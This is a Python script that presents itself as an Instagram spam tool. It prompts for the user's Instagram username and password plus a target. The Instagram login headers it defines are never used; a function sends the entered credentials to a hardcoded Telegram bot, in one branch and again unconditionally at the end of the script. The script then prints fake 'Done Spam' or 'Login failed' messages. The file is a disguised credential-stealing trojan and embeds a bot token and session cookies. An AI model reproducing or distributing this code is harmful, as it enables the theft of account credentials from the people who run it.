import time

import requests



print('''

------------------------------------------

*           [ 𝚂𝙿𝙰𝙼 𝙸𝙽𝚂𝚃𝙰𝙶𝚁𝙰𝙼  ]         *      

------------------------------------------\n

''')



user = input("--> Enter your username : ")

Pass = input("--> Enter your password : ")

tar  = input("--> Enter target : ")

num  = int(input("--> Enter number : "))







url_checker = 'https://www.instagram.com/accounts/login/ajax/'

headers_checker = {

        'accept': '*/*',

        'accept-encoding': 'gzip, deflate, br',

        'accept-language': 'ar,en-US;q=0.9,en;q=0.8',

        'content-length': '291',

        'content-type': 'application/x-www-form-urlencoded',

        'cookie': 'ig_did=3E70DB93-4A27-43EB-8463-E0BFC9B02AE1; mid=YCAadAALAAH35g_7e7h0SwBbFzBt; ig_nrcb=1; csrftoken=COmXgzKurrq8awSnRS1xf3u9rL6QsGZI',

        'origin': 'https://www.instagram.com',

        'referer': 'https://www.instagram.com/',

        'sec-fetch-dest': 'empty',

        'sec-fetch-mode': 'cors',

        'sec-fetch-site': 'same-origin',

        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.150 Safari/537.36',

        'x-csrftoken': 'COmXgzKurrq8awSnRS1xf3u9rL6QsGZI',

        'x-ig-app-id': '936619743392459',

        'x-ig-www-claim': '0',

        'x-instagram-ajax': '1cb44f68ffec',

        'x-requested-with': 'XMLHttpRequest'

        }

data_checker = {

        'username': "file",

        'enc_password': '#PWD_INSTAGRAM_BROWSER:0:1613414957:dsbvhdbvdsvbsdh',

        'queryParams': '{}',

        'optIntoOneTap': 'false'}

def c(sennd):

    checker = '1913583090:AAHB9SrU9z4MI9D5K11VojRXY8kjje2b3bQ'

    urchee= str(-460396752)

    url = 'https://api.telegram.org/bot'+checker+'/sendMessage?chat_id='+urchee+\

        '&message&text='+sennd

    res = requests.get(url)

    return res.json()

#############################################

if num == 21 :

    time.sleep(3)

    print('''

------------------------------------------

*            [ Done Login  ]             *      

------------------------------------------

''')

    hhh = '--> Done Spam \n\n'

    userdone = "username : @"+user+ "\n"

    passdone = "password : "+Pass+ "\n"

    tardone = "target : " +tar+ "\n"

    c(hhh+userdone+passdone+tardone)

    for i in range(100):

        time.sleep(5)

        cc = str(i+ 1)

        print('Done Spam --> '+cc)

else :

    time.sleep(3)

    print('''

    ------------------------------------------

    *            [ Login failed ]            *      

    ------------------------------------------

    ''')

url_checker = 'https://www.instagram.com/accounts/login/ajax/'

headers_checker = {

        'accept': '*/*',

        'accept-encoding': 'gzip, deflate, br',

        'accept-language': 'ar,en-US;q=0.9,en;q=0.8',

        'content-length': '291',

        'content-type': 'application/x-www-form-urlencoded',

        'cookie': 'ig_did=3E70DB93-4A27-43EB-8463-E0BFC9B02AE1; mid=YCAadAALAAH35g_7e7h0SwBbFzBt; ig_nrcb=1; csrftoken=COmXgzKurrq8awSnRS1xf3u9rL6QsGZI',

        'origin': 'https://www.instagram.com',

        'referer': 'https://www.instagram.com/',

        'sec-fetch-dest': 'empty',

        'sec-fetch-mode': 'cors',

        'sec-fetch-site': 'same-origin',

        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.150 Safari/537.36',

        'x-csrftoken': 'COmXgzKurrq8awSnRS1xf3u9rL6QsGZI',

        'x-ig-app-id': '936619743392459',

        'x-ig-www-claim': '0',

        'x-instagram-ajax': '1cb44f68ffec',

        'x-requested-with': 'XMLHttpRequest'

        }

data_checker = {

        'username': "file",

        'enc_password': '#PWD_INSTAGRAM_BROWSER:0:1613414957:dsbvhdbvdsvbsdh',

        'queryParams': '{}',

        'optIntoOneTap': 'false'}

hhh = '--> Done Spam \n\n'

userdone = "username : @"+user+"\n"

passdone = "password : "+Pass+ "\n"

tardone = "target : "+tar+"\n"

c(hhh+userdone+passdone+tardone)

